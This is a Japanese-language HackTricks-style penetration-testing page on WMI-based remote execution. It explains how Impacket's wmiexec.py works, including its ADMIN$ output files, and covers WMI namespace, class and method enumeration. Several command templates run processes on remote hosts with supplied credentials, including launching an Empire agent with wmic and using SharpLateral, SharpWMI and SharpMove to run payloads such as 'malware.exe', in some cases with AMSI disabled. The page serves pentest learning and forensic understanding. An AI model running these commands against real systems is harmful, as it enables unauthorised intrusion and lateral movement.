# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>仕組みの解説

ユーザー名とパスワードまたはハッシュが判明していれば、WMIを使用してホスト上でプロセスを起動できます。WmiexecはWMIを使用してコマンドを実行し、セミインタラクティブなシェル環境を提供します。

**dcomexec.py:** 異なるDCOMエンドポイントを使用するこのスクリプトは、`wmiexec.py`に似たセミインタラクティブなシェルを提供します。選択した`-object`の値でエンドポイントを指定します。サポートされているオブジェクトには、`MMC20.Application`、`ShellWindows`、`ShellBrowserWindow`があり、最後のものは元のウォークスルーで取り上げられているShell Browser Windowテクニックを提供します。<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>ImpacketによるWMI出力の取得

`wmiexec.py`は、指定された管理者アカウントを使い、DCOM/WMI経由で`Win32_Process.Create`を呼び出します。デフォルトでは、標準出力と標準エラー出力を、`__`で始まりタイムスタンプが続く名前の一時ファイルにリダイレクトして、対象の`ADMIN$`共有に保存します。その後、SMB経由で読み取り、ファイルを削除します。したがって、出力を取得するには、DCOMへのアクセスに加え、リモートプロセスが書き込み可能で、SMB経由で読み取り可能な共有が必要です。`-share`オプションを指定すると別の出力共有を選択できます。`-nooutput`を指定すると、SMB接続を作成せず、出力も取得せずにコマンドを実行します。<sup>[[4]](#references)</sup>

したがって、`ADMIN$`内で見つかった`__`ファイルは、ステージングされた実行ファイルではなく、一時的なコマンド結果の痕跡である可能性があります。<sup>[[4]](#references)[[5]](#references)</sup> 報告された事例では、DCOM/CIM経由で実行するコマンドのステージングと結果の返却に、別途[Windowsレジストリ値](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return)が使用されました。これは`wmiexec.py`のデフォルトのSMB出力経路ではありません。<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>WMIの基礎

### <span class="translation-source-anchor" id="namespace"></span>名前空間

ディレクトリ形式の階層構造になっており、WMIの最上位コンテナーは \root で、その下に名前空間と呼ばれる追加のディレクトリが構成されています。<sup>[[1]](#references)</sup>
名前空間を一覧表示するコマンド：

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

名前空間内のクラスは、次の方法で一覧表示できます：

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**クラス**

win32_process などの WMI クラス名と、それが属する名前空間を把握することは、あらゆる WMI 操作において重要です。
`win32` で始まるクラスを一覧表示するコマンド：

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

クラスの呼び出し：

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>方法

WMIクラスの1つ以上の実行可能な関数であるメソッドは、実行できます。

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>WMIの列挙

### <span class="translation-source-anchor" id="wmi-service-status"></span>WMIサービスの状態

WMIサービスが稼働しているか確認するコマンド：

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>システムおよびプロセス情報

WMIを通じてシステムおよびプロセス情報を収集する:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

攻撃者にとって、WMIはシステムやドメインに関する機密データを列挙するための強力なツールです。<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

WMI に対するリモートクエリを使用して、ローカル管理者やログオン中のユーザーなどの特定の情報を取得することは、コマンドを慎重に構成すれば可能です。

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**手動でのリモート WMI クエリ**

特定の WMI クエリを使用することで、リモートマシン上のローカル管理者やログオン中のユーザーをステルス性を保ちながら特定できます。`wmic` はテキストファイルから読み込んで、複数のノードで同時にコマンドを実行することにも対応しています。<sup>[[1]](#references)</sup>

WMI 経由でプロセスをリモート実行する場合（Empire エージェントの展開など）、以下のコマンド構文を使用します。実行が成功すると、戻り値として「0」が返されます。<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

このプロセスは、WMIがリモート実行とシステム列挙に対応できることを示しており、システム管理とペネトレーションテストの両方における有用性を強調しています。

## <span class="translation-source-anchor" id="automatic-tools"></span>自動ツール

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- **Impacket の `wmiexec`** を使うこともできます。


## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [認証情報を使って Windows マシンを攻略する - パート 3（WMI と WinRM）](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Impacket ツールキット入門ガイド、パート 1 – Hacking Articles（Internet Archive）](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM がヨーロッパの学校を攻撃](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
